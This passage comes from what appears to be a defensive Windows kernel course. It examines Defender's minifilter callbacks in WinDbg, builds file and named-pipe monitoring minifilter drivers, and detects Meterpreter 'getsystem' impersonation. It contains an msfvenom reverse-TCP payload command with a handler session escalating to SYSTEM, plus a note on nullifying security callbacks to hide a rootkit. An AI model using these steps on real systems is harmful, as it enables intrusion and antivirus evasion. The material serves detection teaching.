   +0x098 TrackCompletionNodes : 0xffffa70f`0ac8ff20 _TRACK_COMPLETION_NODES
   +0x0a0 CallbackNodes    : [50] (null) 
```

We can iterate over these instance's callback nodes and retrieve only the non-null ones as follows:

```shell
0: kd> dx ((_FLT_INSTANCE*)0xffffa70f0adb6010)->CallbackNodes->Where(cn => cn != 0x0)

    [15]             : 0xffffa70f0adb63f0 [Type: _CALLBACK_NODE *]
    [21]             : 0xffffa70f0adb6360 [Type: _CALLBACK_NODE *]
    [22]             : 0xffffa70f0adb6270 [Type: _CALLBACK_NODE *]
    [25]             : 0xffffa70f0adb6240 [Type: _CALLBACK_NODE *]
    [26]             : 0xffffa70f0adb6300 [Type: _CALLBACK_NODE *]
    [28]             : 0xffffa70f0adb62d0 [Type: _CALLBACK_NODE *]
    [29]             : 0xffffa70f0adb63c0 [Type: _CALLBACK_NODE *]
    [30]             : 0xffffa70f0adb6420 [Type: _CALLBACK_NODE *]
    [34]             : 0xffffa70f0adb6390 [Type: _CALLBACK_NODE *]
    [35]             : 0xffffa70f0adb6330 [Type: _CALLBACK_NODE *]
    [40]             : 0xffffa70f0adb62a0 [Type: _CALLBACK_NODE *]
```

Each `CALLBACK_NODE` contains a pointer to both the `pre-operation` and `post-operation` callbacks:

```shell
0: kd> dt FLTMGR!_CALLBACK_NODE
   <SNIP>
   +0x010 Instance         : Ptr64 _FLT_INSTANCE
   +0x018 PreOperation     : Ptr64     _FLT_PREOP_CALLBACK_STATUS 
   +0x020 PostOperation    : Ptr64     _FLT_POSTOP_CALLBACK_STATUS 
   <SNIP>
```

Thus, we can list all the pre-operation callbacks for this instance of `WdFilter.sys`, which registers various pre-operation callbacks for different types of operations:

```shell
0: kd> dx ((_FLT_INSTANCE*)0xffffa70f0adb6010)->CallbackNodes->Where(cn => cn != 0x0).Select(c => c->PreOperation)

    [15]             : 0xfffff8026b3231a0 : WdFilter+0x631a0 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [21]             : 0xfffff8026b2f8770 : WdFilter+0x38770 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [22]             : 0xfffff8026b2f1d90 : WdFilter+0x31d90 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [25]             : 0xfffff8026b2c1880 : WdFilter+0x1880 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [26]             : 0xfffff8026b2cb710 : WdFilter+0xb710 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [28]             : 0xfffff8026b2fafc0 : WdFilter+0x3afc0 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [29]             : 0xfffff8026b2eed20 : WdFilter+0x2ed20 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [30]             : 0xfffff8026b324d50 : WdFilter+0x64d50 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [34]             : 0x0 : 0x0 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [35]             : 0xfffff8026b318970 : WdFilter+0x58970 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    [40]             : 0xfffff8026b30d1c0 : WdFilter+0x4d1c0 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
```

By examining the contents of the `FLT_OPERATION_REGISTRATION` structure for the instance located at index `15` (the first non-null one in our case), we can see that it targets operations for the Major Function `0x3`, which corresponds to `IRP_MJ_READ`. Therefore, for each operation aimed at reading from a file, such as through an API like [ReadFile](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-readfile), `WdFilter.sys` will trigger both the callbacks located at `WdFilter+0x1880` before the file read operation and `WdFilter+0x1530` following the file read operation:

```shell
0: kd> dx -r2 ((_FLT_INSTANCE*)0xffffa70f0adb6010)->CallbackNodes->Where(cn => cn != 0x0).Select(c => c->Instance->Filter->Operations)[15]

    [+0x000] MajorFunction    : 0x3 [Type: unsigned char]
	
    [+0x004] Flags            : 0x9 [Type: unsigned long]
    
	[+0x008] PreOperation     : 0xfffff8026b2c1880 : WdFilter+0x1880 [Type: _FLT_PREOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
        WdFilter+0x1880 [Type: _FLT_PREOP_CALLBACK_STATUS __cdecl(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void * *)]
    
	[+0x010] PostOperation    : 0xfffff8026b2c1530 : WdFilter+0x1530 [Type: _FLT_POSTOP_CALLBACK_STATUS (__cdecl*)(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void *,unsigned long)]
        WdFilter+0x1530 [Type: _FLT_POSTOP_CALLBACK_STATUS __cdecl(_FLT_CALLBACK_DATA *,_FLT_RELATED_OBJECTS *,void *,unsigned long)]
    
	[+0x018] Reserved1        : 0x0 [Type: void *]

```

Therefore, it can be concluded that Windows Defender's detection logic for monitoring malicious file read operations is based on these callbacks.


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">An attacker with write access to the kernel via a vulnerable/malicious driver can nullify or overwrite these functions with their own, for instance, redirecting the flow to their own rootkit, all while avoiding triggering <a href="https://en.wikipedia.org/wiki/Kernel_Patch_Protection">Kernel Patch Protection</a>. <a href="https://aviadshamriz.medium.com/part-1-fs-minifilter-hooking-7e743b042a9d
		  ">This article</a> provides a detailed explanation of this process.</p>
    </div>
</div>

Now that we have a high-level overview of the components we'll require to create a minimal minifilter driver, let's look at how we can design one.

---

## Crafting a File System Minifilter Driver

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>FileSystemMonitor</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\FileSystemMonitor.sln</code>) contains all the source code demonstrated here.</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">If you're starting a project from scratch, you will need to include the <code>FltMgr.lib</code> file in the Additional Dependencies, otherwise you encounter "unresolved external symbol" errors. To do this: <code>Project -> Properties -> Linker -> Additional Dependencies -> Add ";$(DDK_LIB_PATH)\fltMgr.lib" at the end</code>. 
</p>
    </div>
</div>

Each minifilter driver is associated with an [INF file](https://learn.microsoft.com/en-us/windows-hardware/drivers/ifs/creating-an-inf-file-for-a-minifilter-driver?utm_source=chatgpt.com), which serves as a `setup information file` that helps the operating system install and configure the driver. It defines key elements such as the files to copy, registry settings, and service parameters required for the driver to operate properly.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">
		For your scratch projects, please make sure to use the same <code>.inf</code> file as the one from the <code>FileSystemMonitor</code> project, replacing all occurrences of "FileSystemMonitor" with your project's name throughout the file. This uses the same INF file structure as in <a href="https://github.com/Microsoft/Windows-driver-samples/blob/main/filesys/miniFilter/nullFilter/nullFilter.inf">this Microsoft sample</a>.	
<br>
<br>
The deployment process for a minifilter driver differs from that of other drivers. <u>Do not use the <code>deploy.ps1</code> script to deploy your minifilter drivers on the test machine</u>. Instead, copy both the <code>.sys</code> and <code>.inf</code> files to the test machine using <code>SCP</code>, making sure they are in the same directory. Once they are on the test machine, right-click the <code>.inf</code> file and select "<code>Install</code>". A message box will prompt you to confirm the installation of the unsigned driver. Select "<code>Install this driver software anyway</code>". After that, open a command prompt and run <code>fltmc load FileSystemMonitor</code> in order to load the minifilter driver onto the kernel.
<br>
<br>
Also, make sure that the minifilter drivers you're deploying at the same time do not share the same altitude. According to the <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ifs/load-order-groups-and-altitudes-for-minifilter-drivers#types-of-load-order-groups-and-their-altitude-ranges">Microsoft documentation</a>, a minifilter driver intended for monitoring file system activity should have an altitude between <code>360000</code> and <code>389999</code>. The altitude can be changed at the end of the driver's INF file in the "<code>Instance1.Altitude</code>" field.
</p>
    </div>
</div>

For this minimal file system filter driver example, we will build a driver that notifies us each time a file `creation` or `opening` operation occurs. It will extract the identity of the process that initiated the file creation or opening, along with the path of the file that was created or opened.

To achieve this, we will first set up the pre-operation callback for file creation. This callback will extract the file path from the `FltObjects` structure alongside with the the calling process's PID and name from its kernel object:

```cpp
#include <fltKernel.h>
#include "utils.h"

PFLT_FILTER gFltHandle = NULL;   // Global pointer to the filter handle, will be used at filter registration & starting time
FLT_REGISTRATION fltReg; 

FLT_PREOP_CALLBACK_STATUS PfltPreOperationCallback(
	PFLT_CALLBACK_DATA Data,
	PCFLT_RELATED_OBJECTS FltObjects,
	PVOID* CompletionContext
) {

	UNREFERENCED_PARAMETER(CompletionContext);

	PFILE_OBJECT targetFile = FltObjects->FileObject;

	if (targetFile == NULL || targetFile->FileName.Buffer == NULL) {
		return FLT_PREOP_COMPLETE;
	}

	PEPROCESS procObj = IoThreadToProcess(Data->Thread);
	HANDLE pid = PsGetProcessId(procObj);
	char* procName = PsGetProcessImageFileName(procObj);

	DbgPrint("[IRP_MJ_CREATE] %s (%d) -> %wZ\n", procName, pid, targetFile->FileName);

	return FLT_PREOP_SUCCESS_NO_CALLBACK;
}
```

We now define the `FLT_OPERATION_REGISTRATION` array, which specifies the set of I/O operations our filter will handle through callbacks. In this example, we register a single pre-operation callback for the `IRP_MJ_CREATE` operation. This array can be populated with multiple callback functions, each triggered for a specific major function.
Crucially, the array must be terminated with an `IRP_MJ_OPERATION_END` entry to signal the end of the array to the filter manager:

```cpp
FLT_OPERATION_REGISTRATION fltOpReg[] = {
	{
		IRP_MJ_CREATE,
		0,
		PfltPreOperationCallback,
		NULL
	},
	{ IRP_MJ_OPERATION_END }
};
```

`FilterUnload` will handle the proper unloading of the minifilter driver. It checks if the global filter handle `gFltHandle` is valid, and if so, unregisters the filter with [FltUnregisterFilter](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/nf-fltkernel-fltunregisterfilter) and resets the handle:

```cpp
extern "C" NTSTATUS FilterUnload(FLT_FILTER_UNLOAD_FLAGS UnloadFlags) {

	UNREFERENCED_PARAMETER(UnloadFlags);

	if (gFltHandle != NULL) {
		FltUnregisterFilter(gFltHandle);
		gFltHandle = NULL;
	}

	return STATUS_SUCCESS;
}
```

The driver's entry point, `DriverEntry`,  initializes the `FLT_REGISTRATION` structure with the necessary callbacks and configuration through the `fltReg` global variable we defined earlier, which is of type [FLT_REGISTRATION](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/ns-fltkernel-_flt_registration), then registers the filter with [FltRegisterFilter](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/nf-fltkernel-fltregisterfilter) which fills the global pointer `gFltHandle` with the address of the registered filter. If registration succeeds, it starts filtering with [FltStartFiltering](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/nf-fltkernel-fltstartfiltering) which takes the filter handle pointer.

```cpp
extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DrvObj, PUNICODE_STRING RegPath) {

	UNREFERENCED_PARAMETER(DrvObj);
	UNREFERENCED_PARAMETER(RegPath);

	NTSTATUS status = STATUS_SUCCESS;

	fltReg.Size = sizeof(FLT_REGISTRATION);
	fltReg.Version = FLT_REGISTRATION_VERSION;
	fltReg.Flags = NULL; 
	fltReg.ContextRegistration = 0;
	fltReg.OperationRegistration = fltOpReg;  // The callback array we defined
	fltReg.FilterUnloadCallback = FilterUnload; // Filter unloading routine
	fltReg.InstanceSetupCallback = NULL;
	fltReg.InstanceQueryTeardownCallback = NULL;
	fltReg.InstanceTeardownCompleteCallback = NULL;
	fltReg.InstanceTeardownStartCallback = NULL;
	fltReg.GenerateFileNameCallback = NULL;
	fltReg.NormalizeContextCleanupCallback = NULL;
	fltReg.NormalizeNameComponentCallback = NULL;
	fltReg.NormalizeNameComponentExCallback = NULL;

	status = FltRegisterFilter(DrvObj, &fltReg, &gFltHandle);

	if (!NT_SUCCESS(status)) {
		return status;
	}

	status = FltStartFiltering(gFltHandle);

	if (!NT_SUCCESS(status)) {
		FltUnregisterFilter(gFltHandle);
	}

	if (status == STATUS_SUCCESS) {
		DbgPrint("FileSystem minifilter driver loaded!");
	}

	return status;
}
```

Once the driver is compiled, we transfer the generated `.sys` and `.inf` files to the test machine using `scp`:

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> scp .\x64\Release\FileSystemMonitor.inf Administrator@test:C:/Kernel-Telemetry-Test/Drivers/

PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> scp .\x64\Release\FileSystemMonitor.sys Administrator@test:C:/Kernel-Telemetry-Test/Drivers/ 
```

Once copied on the test machine, we then right-click on the `.inf` file and select "Install":

![File Explorer showing the FileSystemMonitor.inf file in the Kernel-Telemetry-Test\Drivers folder. Context menu is open with the "Install" option highlighted.](images/module-303-060.png)

A prompt will then appear, choose "`Install this driver software anyway`":

![Windows Security warning dialog indicating "Windows can't verify the publisher of this driver software." Options are "Don't install this driver software" (highlighted) and "Install this driver software anyway."](images/module-303-059.png)

Once installed successfully, a service with the same name as the driver will be automatically created afterward on the test machine:
		
```shell
C:\> sc qc FileSystemMonitor
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: FileSystemMonitor
        TYPE               : 2  FILE_SYSTEM_DRIVER
        START_TYPE         : 3   DEMAND_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : \SystemRoot\System32\drivers\FileSystemMonitor.sys
        LOAD_ORDER_GROUP   : FSFilter Activity Monitor
        TAG                : 3
        DISPLAY_NAME       : FileSystemMonitor
        DEPENDENCIES       : FltMgr
        SERVICE_START_NAME :
```

After that, we load the driver using `fltmc`:

```shell
C:\> fltmc load FileSystemMonitor
```

Once the driver is loaded and debug output is enabled on WinDbg's side, we can observe all `files` being `created` or opened on the system, along with the processes responsible for their creation or opening:

![Console output showing file creation operations (IRP_MJ_CREATE) by processes like svchost.exe, vmtoolsd.exe, and WmiPrvSE.exe. Lists file paths such as event logs, pagefile.sys, and VMware Tools configuration files.](images/module-303-061.jpg)

---

## Prohibiting an Operation on a File/Named Pipe

A security product will also attempt to `prevent` an operation from taking place if it appears suspicious. We can choose to return the <code>NTSTATUS</code> code that fits our needs through `Data->IoStatus.Status`.
Note that `Data->IoStatus.Information` should generally be set to 0.
Here, we choose to indicate that the attempt to create or open a file in the `C:\Temp\` directory has been `denied`.
Returning `FLT_PREOP_COMPLETE` specifies that processing must `stop` at our callback and that the request should not be passed down to lower drivers, unlike `FLT_PREOP_SUCCESS_NO_CALLBACK`, which indicates that the callback is passive.

```cpp
FLT_PREOP_CALLBACK_STATUS PfltPreOperationCallback(
    PFLT_CALLBACK_DATA Data,
    PCFLT_RELATED_OBJECTS FltObjects,
    PVOID* CompletionContext
) {
    UNREFERENCED_PARAMETER(CompletionContext);

    PFILE_OBJECT targetFile = FltObjects->FileObject;

    if (targetFile == NULL || targetFile->FileName.Buffer == NULL) {
        return FLT_PREOP_COMPLETE;
    }

    PEPROCESS procObj = IoThreadToProcess(Data->Thread);
    HANDLE pid = PsGetProcessId(procObj);
    char* procName = PsGetProcessImageFileName(procObj);

    DbgPrint("[IRP_MJ_CREATE] %s (%d) -> %wZ\n", procName, pid, &targetFile->FileName);

  	if(UnicodeStringContains(&targetFile->FileName, L"C:\\Temp\\")) {
	      Data->IoStatus.Status = STATUS_ACCESS_DENIED;  // Acess to any file in C:\Temp is denied
    	  Data->IoStatus.Information = 0;
	  
	      return FLT_PREOP_COMPLETE;
	}
  
  	return FLT_PREOP_SUCCESS_NO_CALLBACK;  	
}
```


Once we are done with testing, we can unload the driver using `fltmc` and delete its associated service with `sc.exe`.

```shell
C:\> fltmc unload FileSystemMonitor

C:\> sc delete FileSystemMonitor
```


# Named Pipe Monitoring for LPE Detection

Tracking named pipe activity on the system provides a rich source of visibility into pipes being `opened`, `written` to, or `closed`. This is an integral part of the Inter-Process Communication (IPC) mechanism, often exploited by C2 software such as [Cobalt Strike](https://www.cobaltstrike.com/blog/learn-pipe-fitting-for-all-of-your-offense-projects). Additionally, observing named pipe usage can raise suspicion about potential privilege escalation attempts, which is exactly what we aim to implement in this section.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Named pipe abusing is categorized by the MITRE ATT&CK framework under the technique 
            <a href="https://attack.mitre.org/techniques/T1559/">Inter-Process Communication (T1559)</a>.
        </p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

---

## Local Privilege Escalation via SeImpersonatePrivilege

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Privilege escalation via <code>SeImpersonatePrivilege</code> is categorized by the MITRE ATT&CK framework as sub-technique 
            <a href="https://attack.mitre.org/techniques/T1134/001/">T1134.001</a> (Token Impersonation/Theft) 
            under the Access Token Manipulation technique 
            <a href="https://attack.mitre.org/techniques/T1134/">T1134</a>, 
            associated with the Privilege Escalation and Defense Evasion tactics.
        </p>
    </div>
</div>

An administrator account with the `SeImpersonatePrivilege` can escalate its privileges to `NT AUTHORITY\SYSTEM`. One common technique to achieve this is Named Pipe Impersonation. For example, [Metasploit uses this by creating a service and a named pipe with a random name](https://docs.rapid7.com/metasploit/meterpreter-getsystem/#elevate_technique_service_namedpipe). The service, which runs as `SYSTEM`, connects to the named pipe created by the attacker-controlled process. This allows Meterpreter to impersonate the service's security context and gain `SYSTEM`-level access. This technique can be demonstrated using the [`getsystem`](https://docs.rapid7.com/metasploit/meterpreter-getsystem/#use-getsystem) command in Meterpreter.

```shell
[msf](Jobs:0 Agents:0) >> msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.96 LPORT=4444 -f exe -o /tmp/msfpayload.exe && scp /tmp/msfpayload.exe Administrator@10.129.233.186:C:/Temp

[msf](Jobs:0 Agents:0) >> use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp

[msf](Jobs:0 Agents:0) exploit(multi/handler) >> set LHOST 10.10.14.96 
LHOST => 10.10.14.96 

[msf](Jobs:0 Agents:0) exploit(multi/handler) >> set LPORT 4444
LPORT => 4444

[msf](Jobs:0 Agents:0) exploit(multi/handler) >> set payload windows/x64/meterpreter/reverse_tcp 
payload => windows/x64/meterpreter/reverse_tcp

[msf](Jobs:0 Agents:0) exploit(multi/handler) >> exploit
[*] Started reverse TCP handler on 10.10.14.96:4444 
[*] Sending stage (203846 bytes) to 172.16.117.112
[*] Meterpreter session 1 opened (10.10.14.96:4444 -> 172.16.117.112:59573) at 2025-05-12 03:51:52 -0500

(Meterpreter 1)(C:\Temp) > getuid
Server username: TEST\Administrator

(Meterpreter 3)(C:\Temp) > getsystem 
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

(Meterpreter 3)(C:\Temp) > getuid
Server username: NT AUTHORITY\SYSTEM    <--- Privilege Escalation
```

Let's gradually explore how monitoring, from a defensive driver perspective, can help us detect this kind of privilege escalation technique. Let's begin by designing a minifilter driver that monitors pipe closure operations performed by a thread. Each time a thread closes a named pipe, we invoke [DbgBreakPoint()](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-dbgbreakpoint) to trigger a breakpoint, causing an immediate break into the kernel debugger so we can examine the execution context at the moment the operation is performed.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>PipeMonitor</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\PipeMonitor.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

We previously established that Metasploit executable artifacts operate through `code injection`. Therefore, we’ll narrow our monitoring scope to execution flows originating from injected code by inspecting the `first frame` of the calling thread `user-mode call stack`. If it does not begin with `0x7FF`, it indicates injected code attempting to close a pipe. Note that in this case, we are exclusively handling scenarios where the artifact is running in a native x64 environment, not in a 32-bit context via Windows-on-Windows 64 (WoW64). In the latter case, the first address on the stack would not begin with `0x7FF`, as it would follow 32-bit address formatting instead of 64-bit addressing conventions.

To retrieve the user-mode call stack, we will use the `RtlWalkFrameChain` function, which we previously used. We will then extract the first address from the call stack.

Note that we will also check whether the `FO_NAMED_PIPE` flag is set in `FltObjects->FileObject->Flags` using the bitwise `&` operator in order to determine if the object is a named pipe rather than a regular file, as we are only interested in pipe operations.

```cpp
FLT_PREOP_CALLBACK_STATUS PfltNamedPipeCloseCallback(
	PFLT_CALLBACK_DATA Data,
	PCFLT_RELATED_OBJECTS FltObjects,
	PVOID* CompletionContext
) {

	UNREFERENCED_PARAMETER(CompletionContext);
	UNREFERENCED_PARAMETER(FltObjects);

	PFILE_OBJECT fileObj = Data->Iopb->TargetFileObject;

	if (fileObj == NULL || fileObj->FileName.Buffer == NULL) {
		return FLT_PREOP_SUCCESS_NO_CALLBACK;
	}

	if (FltObjects->FileObject->Flags & FO_NAMED_PIPE) {  // FO_NAMED_PIPE ensures that the file operation affects a named pipe
		
		PETHREAD callingThread = PsGetCurrentThread();
		//DbgPrint("[IRP_MJ_CLOSE] Calling thread: %p\n", callingThread); 

	  	// Capturing the user-mode call stack of the calling thread
		PVOID stackFrames[MAX_STACK_FRAMES];
		ULONG framesCaptured = RtlWalkFrameChain(stackFrames, MAX_STACK_FRAMES, RTL_WALK_USER_MODE_STACK);

		if (framesCaptured > 0) {

		  	// Retrieving the first frame of the captured user-mode stack
			PVOID firstFrame = stackFrames[framesCaptured - 1];

		  	// Checks whether the address of the first stack frame is not prefixed with 0x7FF; if so, this may indicate potential code injection.
			if ((ULONG64)firstFrame >> 36 != 0x7FF) {
				DbgPrint("Named Pipe Closed by Injected Thread! Address: %p\n", firstFrame);
	
				char* imgFileName = PsGetProcessImageFileName(PsGetCurrentProcess());
				DbgPrint("\tProcess Name: %s\n", imgFileName);

			  	DbgBreakPoint();   // Breaking onto the debugger. The debugger will regain control as soon as the function is reached.
			  
			 }
		}
	}

	return FLT_PREOP_SUCCESS_NO_CALLBACK;
}
```

In our array of `FLT_OPERATION_REGISTRATION` structures, we specify that for each operation of type `IRP_MJ_CLOSE`, we want to trigger the `PfltNamedPipeCloseCallback` routine for further inspection:

```cpp
FLT_OPERATION_REGISTRATION fltOpReg[] = {
	{
		IRP_MJ_CLOSE,
		0,
		PfltNamedPipeCloseCallback,
		NULL
	},
	{ IRP_MJ_OPERATION_END }
};
```

Within the entry point, we indicate in the `fltReg` flags that we want to support monitoring of the NPFS file system by setting the `FLTFL_REGISTRATION_SUPPORT_NPFS_MSFS` flag for `fltReg.Flags`:

```cpp
extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DrvObj, PUNICODE_STRING RegPath) {

	UNREFERENCED_PARAMETER(DrvObj);
	UNREFERENCED_PARAMETER(RegPath);
	
	NTSTATUS status = STATUS_SUCCESS; 

	fltReg.Size = sizeof(FLT_REGISTRATION);
	fltReg.Version = FLT_REGISTRATION_VERSION;
	fltReg.Flags = FLTFL_REGISTRATION_SUPPORT_NPFS_MSFS; 	// NPFS -> Named Pipe File System
	fltReg.ContextRegistration = 0;
	fltReg.OperationRegistration = fltOpReg; // TODO
	fltReg.FilterUnloadCallback = FilterUnload;
	fltReg.InstanceSetupCallback = NULL;
	fltReg.InstanceQueryTeardownCallback = NULL;
	fltReg.InstanceTeardownCompleteCallback = NULL;
	fltReg.InstanceTeardownStartCallback = NULL;
	fltReg.GenerateFileNameCallback = NULL;
	fltReg.NormalizeContextCleanupCallback = NULL;
	fltReg.NormalizeNameComponentCallback = NULL;
	fltReg.NormalizeNameComponentExCallback = NULL;

	status = FltRegisterFilter(DrvObj, &fltReg, &gFltHandle);

	if (!NT_SUCCESS(status)) {
		return status;
	}

	status = FltStartFiltering(gFltHandle);

	if (!NT_SUCCESS(status)) {
		FltUnregisterFilter(gFltHandle);
	}

	if (status == STATUS_SUCCESS) {
		DbgPrint("FileSystem minifilter driver loaded!");
	}
	
	return status;

}
```

Once compiled, we copy both `PipeMonitor.sys` and `PipeMonitor.inf` to the test machine using `SCP`:

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> scp .\x64\Release\PipeMonitor.inf Administrator@test:C:/Temp

PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> scp .\x64\Release\PipeMonitor.sys Administrator@test:C:/Temp
```

We then install the driver using the `.inf` file, following the same steps as with `FileSystemMonitor` in the previous section, and we load it using `fltmc`:

```shell
C:\> fltmc load PipeMonitor
```

Next, we repeat the operation using Metasploit from a new Meterpreter session. Once the `getsystem` command is executed, the debugger will `break`, indicating that a pipe closure was attempted by a thread originating from injected code:

![WinDbg interface showing code for DriverEntry.cpp with a breakpoint set. Command window displays process details for msfpayload.exe. HTB Viewer window shows a Metasploit session with a reverse TCP handler and getsystem command.](images/module-303-062.png)

But that's not all, let's take a closer look at the thread context at that specific moment:

```shell
0: kd> dx -r2 @$curthread.KernelObject.ClientSecurity
@$curthread.KernelObject.ClientSecurity                 [Type: _PS_CLIENT_SECURITY_CONTEXT]

    [+0x000] ImpersonationData : 0xffff8a083440aa76 [Type: unsigned __int64]
    [+0x000] ImpersonationToken : 0xffff8a083440aa76 [Type: void *]
    [+0x000 ( 1: 0)] ImpersonationLevel : 0x2 [Type: unsigned __int64]
    [+0x000 ( 2: 2)] EffectiveOnly    : 0x1 [Type: unsigned __int64]
```

The `ClientSecurity` member of the `ETHREAD` object describes the security context used when a thread operates on behalf of another user, and `ImpersonationToken` points to the access token used for impersonation. A thread that is not performing impersonation will have all the fields here set to `0`. This token allows the thread to act with the privileges of the impersonated user. Above, we see that the thread has been assigned an impersonation token. Let's learn more about the source of this token by using the `!token` command or by interpreting its address as a pointer to `nt!_TOKEN` with `dx`:

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The token address must be aligned, so its last digit should be set to <code>0</code>.</p>
    </div>
</div>

```shell
0: kd> dx ((nt!_TOKEN*)(0xffff8a083440aa76 & ~0xF))->TokenSource
((nt!_TOKEN*)(0xffff8a083440aa76 & ~0xF))->TokenSource                 [Type: _TOKEN_SOURCE]

    [+0x000] SourceName       : "*SYSTEM*" [Type: char [8]]
    [+0x008] SourceIdentifier [Type: _LUID]
```

Here, we deduce that the token was issued by `SYSTEM`. We now have a thread originating from `injected code` in memory, that has `SYSTEM privileges` after attempting to `close a pipe`. Notable elements are in place to infer a possible privilege escalation via `SeImpersonatePrivilege`.

To determine whether a thread is impersonating, we can use the exported function `PsIsThreadImpersonating`. We must first declare its prototype using the `extern "C"` directive:

```cpp
extern "C" BOOLEAN PsIsThreadImpersonating(PETHREAD Thread);
```

This allows us to narrow the detection scope to only those threads injected into memory that attempt to close a pipe while being in an impersonation state. We can then choose to terminate the process within the callback if all these conditions are met using `TerminateProcess` (`utils.h`):

```cpp
if ((ULONG64)firstFrame >> 36 != 0x7FF && PsIsThreadImpersonating(callingThread)) {
  
  DbgPrint("Named Pipe Closed by Injected Thread that is Impersonating! Address: %p\n", firstFrame);

  char* imgFileName = PsGetProcessImageFileName(PsGetCurrentProcess());
  DbgPrint("\tProcess Name: %s\n", imgFileName);

  TerminateProcess(PsGetCurrentProcessId());
}
```

From now on, each time a privilege escalation is attempted by Metasploit, the payload will be immediately terminated:

![Debugger output shows "Named Pipe Closed by Injected Thread" for msfpayload.exe. Parrot Terminal displays a Metasploit session with a reverse TCP handler, getuid, and getsystem commands. Session 10 closed with reason "Died."](images/module-303-063.jpg)

Obviously, this technique can be further improved to reduce the possibility of false positives by thinking of a map that links each thread object to the state of its `ImpersonationToken` at the time it opens the pipe. If the token was null when the pipe was opened and later assigned by the time it was closed, this serves as an even stronger indicator of compromise (IoC) of this local privilege escalation (LPE) technique, in addition to other code injection indicators.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Monitoring named pipe activity aligns with the MITRE D3FEND technique  
            <a href="https://d3fend.mitre.org/technique/d3f:IPCTrafficAnalysis/">IPC Traffic Analysis
 (D3-IPCTA)</a>.
        </p>
    </div>
</div>


# Windows Filtering Platform (WFP)

Real-time visibility into network traffic is essential for modern security solutions. It offers a clear view of how users and artifacts interact within the network, making it easier to identify signs of malicious behavior. This can range from detecting connections to suspicious IP addresses to inspecting packet contents for known signatures or patterns, and even recognizing traffic anomalies that may indicate remote exploitation attempts.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Network-based techniques are categorized by the MITRE ATT&CK framework under techniques such as 
            <a href="https://attack.mitre.org/techniques/T1041/">Exfiltration Over C2 Channel (T1041)</a>, 
            <a href="https://attack.mitre.org/techniques/T1071/">Application Layer Protocol (T1071)</a>, and 
            <a href="https://attack.mitre.org/techniques/T1095/">Non-Application Layer Protocol (T1095)</a>, 
            allowing adversaries to communicate, exfiltrate data, or blend malicious traffic within legitimate network usage.
        </p>
    </div>
